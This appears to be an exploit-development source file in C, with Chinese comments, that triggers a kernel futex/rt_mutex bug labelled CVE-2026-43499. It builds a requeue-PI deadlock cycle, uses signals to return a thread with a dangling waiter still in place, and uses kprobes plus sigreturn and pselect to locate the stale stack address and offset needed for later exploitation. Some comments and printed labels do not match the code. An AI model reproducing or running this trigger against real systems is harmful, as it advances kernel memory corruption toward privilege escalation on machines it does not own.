/* gobs.c — 用 kprobe events 观测 CVE-2026-43499 的 ghost 是否真的产生
 *
 * guest 内 root 且无 SELinux ⇒ 可挂 debugfs 并写 kprobe_events。观测点：
 *   remove_waiter(t, waiters)          打印 x0/x1  → 得到 waiter 的内核栈地址 W
 *   rt_mutex_adjust_prio_chain(task..) 打印 +0x878(%x0) = task->pi_blocked_on
 * 若 A 从 futex 返回之后，链上仍能看到指向 W 的陈旧指针 ⇒ ghost 确认，
 * 且 W 的绝对值直接给出真实 waiter_off，不必再靠静态推导或盲扫。
 */
#define _GNU_SOURCE
#include <signal.h>
#include <netinet/in.h>
#include <sys/socket.h>
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mount.h>
#include <sys/stat.h>
#include <dirent.h>
#include <sys/syscall.h>
#include <unistd.h>

#define OP_LOCK_PI          6
#define OP_UNLOCK_PI        7
#define OP_WAIT_REQUEUE_PI  11
#define OP_CMP_REQUEUE_PI   12
#define OP_PRIVATE          (1u << 7)

static int fx(void *u, int op, int v, void *to, void *u2, int v3) {
    return (int)syscall(SYS_futex, u, op, v, to, u2, v3);
}
static int mytid(void) { return (int)syscall(SYS_gettid); }

static uint32_t Af[16], Bf[16], Xf[16];
static volatile int a_tid, a_returned, stop_reader, a_ready;
static const char *TR = "/sys/kernel/debug/tracing/";

static int wf(const char *rel, const char *s) {
    char p[256];
    snprintf(p, sizeof p, "%s%s", TR, rel);
    int f = open(p, O_WRONLY, 0644);
    if (f < 0) { printf("    [!] open %s errno=%d (%s)\n", p, errno, strerror(errno)); return -1; }
    ssize_t n = write(f, s, strlen(s));
    close(f);
    if (n < 0) printf("    [!] write %s <- \"%s\" errno=%d (%s)\n", rel, s, errno, strerror(errno));
    else printf("    [ok] %s <- %s", rel, s);
    return n < 0 ? -1 : 0;
}
static int file_ok(const char *rel) {
    char p[256];
    snprintf(p, sizeof p, "%s%s", TR, rel);
    return access(p, F_OK) == 0;
}

/* 读 trace_pipe，把事件原样打印（带 T 标记便于 grep） */
static void *reader(void *arg) {
    (void)arg;
    int f = open("/sys/kernel/debug/tracing/trace_pipe", O_RDONLY);
    if (f < 0) { printf("  [!] trace_pipe errno=%d\n", errno); return NULL; }
    char buf[8192];
    while (!stop_reader) {
        ssize_t n = read(f, buf, sizeof buf - 1);
        if (n <= 0) { if (errno == EINTR) continue; usleep(50000); continue; }
        buf[n] = 0;
        char *p = buf;
        while ((p = strchr(p, '\n'))) {
            char *line = buf;
            /* 只关心我们的事件 */
            if (strstr(line, "g_rem") || strstr(line, "g_adj") || strstr(line, "g_tb") ||
                strstr(line, "g_cp") || strstr(line, "TRACING")) {
                /* 精简输出 */
                printf("  <RAW> %.150s\n", line);
                fflush(stdout);
            }
            p++;
            memmove(buf, p, strlen(p) + 1);
        }
        p = buf;
    }
    close(f);
    return NULL;
}

static int c_tid;
static void *threadA(void *x) {
    (void)x;
    a_tid = mytid();
    /* 1) A 先持有一个 PI 锁 Xf（稍后让 C 阻塞在它上面 → 形成环） */
    errno = 0;
    int l = fx(&Xf[0], OP_LOCK_PI | OP_PRIVATE, a_tid, NULL, NULL, 0);
    printf("  [A] LOCK_PI(Xf) -> %d errno=%d Xf=0x%x (tid=%d)\n", l, errno, Xf[0], a_tid);
    fflush(stdout);
    usleep(300000);
    /* 2) A 挂进 requeue 源，pivot = Bf（由 C 持有） */
    /* 带绝对超时进 WAIT_REQUEUE_PI：被 requeue 后 A 进入 rtmutex 的不可中断等待，
     * 但 futex 层的 abs_time 到期会让 A 带着"仍挂在 B 树上的 waiter"返回 ⇒ ghost */
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    ts.tv_sec += 1; ts.tv_nsec += 500000000;      /* 1.5s：留出 requeue 时间窗 */
    a_ready = 1;
    printf("  [A] 进入 WAIT_REQUEUE_PI(&Af, pivot=&Bf)  绝对超时+250ms\n");
    fflush(stdout);
    errno = 0;
    int r = fx(&Af[0], OP_WAIT_REQUEUE_PI | OP_PRIVATE, 0, &ts, &Bf[0], 0);
    printf("  [A] WAIT_REQUEUE_PI 返回 %d errno=%d (%s)  <== 若 EDEADLK/ETIMEDOUT 则 A 已带悬挂 waiter 返回\n", r, errno, strerror(errno));
    fflush(stdout);
    a_returned = 1;
    printf("  [A] 已返回；现在制造一次 sigreturn 回填，观测落点地址\n");
    fflush(stdout);
    raise(SIGUSR2);              /* 第二次信号：handler→rt_sigreturn→copy_from_user(512) */
    printf("  [A] sigreturn 完成\n"); fflush(stdout);
    { fd_set rs, ws, es;
      FD_ZERO(&rs); FD_ZERO(&ws); FD_ZERO(&es);
      int lf = open("/dev/null", O_RDONLY); FD_SET(lf, &rs);
      struct timespec z = {0, 0};
      for (int k = 0; k < 4; k++) {
          errno = 0;
          int n = syscall(SYS_pselect6, 8, &rs, &ws, &es, &z, NULL);
          if (k == 0) printf("  [A] pselect(64) -> %d errno=%d  <== 此刻 g_ps/g_cp 给出本线程浅栈落点\n", n, errno);
          usleep(120000);
      }
      fflush(stdout);
    }
    for (;;) pause();
    return NULL;
}
/* C：先拿住 pivot Bf，再阻塞到 A 的 Xf 上 ⇒ requeue 时形成死锁环 */
static void *threadC2(void *x) {
    (void)x;
    c_tid = mytid();
    errno = 0;
    int l = fx(&Bf[0], OP_LOCK_PI | OP_PRIVATE, c_tid, NULL, NULL, 0);
    printf("  [C] LOCK_PI(Bf) -> %d errno=%d Bf=0x%x (tid=%d)\n", l, errno, Bf[0], c_tid);
    fflush(stdout);
    usleep(300000);
    printf("  [C] 阻塞到 A 持有的 Xf：LOCK_PI(Xf) ...\n");
    fflush(stdout);
    errno = 0;
    int d = fx(&Xf[0], OP_LOCK_PI | OP_PRIVATE, c_tid, NULL, NULL, 0);
    printf("  [C] LOCK_PI(Xf) 返回 %d errno=%d (%s)\n", d, errno, strerror(errno));
    fflush(stdout);
    for (;;) pause();
    return NULL;
}

int main(void) {
    mkdir("/sys/kernel/debug", 0755);
    errno = 0;
    if (mount("none", "/sys/kernel/debug", "debugfs", 0, NULL))
        printf("  mount debugfs -> errno=%d (%s)\n", errno, strerror(errno));
    printf("== gobs ==  kprobe_events %s\n", file_ok("kprobe_events") ? "可用" : "不可用");
    if (!file_ok("kprobe_events")) { printf("  无法观测，退出\n"); return 1; }

    wf("tracing_on", "1\n");
    wf("kprobe_events", "\n");
    wf("kprobe_events", "p:g_rem remove_waiter t=%x0 w=%x1\n");
    wf("kprobe_events", "p:g_adj rt_mutex_adjust_prio_chain task=%x0 pb=+2168(%x0)\n");
    wf("kprobe_events", "p:g_tb task_blocks_on_rt_mutex task=%x0 wt=%x1 pb=+2168(%x0)\n");
    wf("kprobe_events", "p:g_cp __arch_copy_from_user d=%x0 src=%x1 n=%x2\n");
    wf("events/kprobes/g_rem/enable", "1\n");
    wf("events/kprobes/g_adj/enable", "1\n");
    wf("events/kprobes/g_tb/enable", "1\n");
    wf("events/kprobes/g_cp/enable", "1\n");
    wf("events/kprobes/g_cp/filter", "n >= 8 && n <= 256\n");

    {   /* 让内核自己回答：事件到底建在哪 */
        char bb[2048];
        int f = open("/sys/kernel/debug/tracing/kprobe_events", O_RDONLY);
        if (f >= 0) { ssize_t n = read(f, bb, sizeof bb - 1); close(f);
            if (n > 0) { bb[n] = 0; printf("  [kprobe_events 实际内容] %s\n", bb); }
            else printf("  [kprobe_events] 空\n"); }
        DIR *d = opendir("/sys/kernel/debug/tracing/events");
        if (d) { struct dirent *e; printf("  events/ 目录:");
                 while ((e = readdir(d))) if (e->d_name[0] != '.') printf(" %s", e->d_name);
                 printf("\n"); closedir(d); }
        DIR *d2 = opendir("/sys/kernel/debug/tracing/events/kprobes");
        if (d2) { struct dirent *e; printf("  events/kprobes/:");
                  while ((e = readdir(d2))) if (e->d_name[0] != '.') printf(" %s", e->d_name);
                  printf("\n"); closedir(d2); }
        else printf("  events/kprobes 不存在 errno=%d\n", errno);
        fflush(stdout);
    }
    pthread_t rd, ta, tc2;
    pthread_create(&rd, NULL, reader, NULL);
    pthread_create(&ta, NULL, threadA, NULL);
    pthread_create(&tc2, NULL, threadC2, NULL);
    while (!a_ready) usleep(10000);
    usleep(350000);   /* 确保 A 已进入 futex 等待 */

    printf("\n  [main] 期望：Bf 归 C，Xf 归 A，C 正阻塞在 Xf ⇒ 环已构成\n");
    printf("  [main] Bf=0x%x Xf=0x%x  (a_tid=%d c_tid=%d)\n", Bf[0], Xf[0], a_tid, c_tid);

    printf("\n  [main] CMP_REQUEUE_PI（观察 remove_waiter 打印的 waiter 地址）\n");
    fflush(stdout);
    errno = 0;
    int q = fx(&Af[0], OP_CMP_REQUEUE_PI | OP_PRIVATE, 1, (void *)1, &Bf[0], 0);
    printf("  [main] -> %d errno=%d (%s)  <== >0 才表示真有 waiter 被挂上\n",
           q, errno, strerror(errno));
    /* 上游 #444 的关键手法：EDEADLK 一出现就立刻给 A 发信号，使 A 带着
     * 已悬挂的 waiter 直接返回用户态（不等 futex 超时）。*/
    errno = 0;
    long tk = syscall(SYS_tgkill, syscall(SYS_getpid), a_tid, SIGUSR1);
    printf("  [main] early tgkill(A,%d) -> %ld errno=%d\n", SIGUSR1, tk, errno);
    for (int i=0;i<40 && !a_returned;i++) usleep(100000);

    printf("\n  [main] A 是否已从 futex 返回: %d\n", a_returned);
    printf("  [main] 现在驱动 A 的 PI 链（sched_setscheduler）看 pb 是否仍指向旧栈\n");
    fflush(stdout);
    struct { uint32_t size, policy, flags; int32_t nice; uint64_t r[4]; } sa;
    memset(&sa, 0, sizeof sa);
    sa.size = sizeof sa;
    sa.policy = 0;                       /* SCHED_OTHER，把 A 从 RT 拉回来 */
    for (int i = 0; i < 8; i++) {
        errno = 0;
        long r = syscall(SYS_sched_setattr, a_tid, &sa, 0);
        printf("  [main] sched_setattr(A) #%d -> %ld errno=%d (%s)\n",
               i, r, errno, r ? strerror(errno) : "ok");
        fflush(stdout);
        usleep(200000);
    }
    printf("\n  == 观察结束；上面每条 <TRACE> 都是内核真实事件 ==\n");
    printf("     判读：g_rem 的 w= 若之后仍在 g_adj/g_tb 的 pb= 里出现，");
    printf("           ⇒ A 返回后 pi_blocked_on 仍指向它已失效的栈帧 = ghost 成立\n");
    fflush(stdout);
    stop_reader = 1;
    usleep(300000);
    sync();
    for (volatile long i = 0;; i++);
    return 0;
}
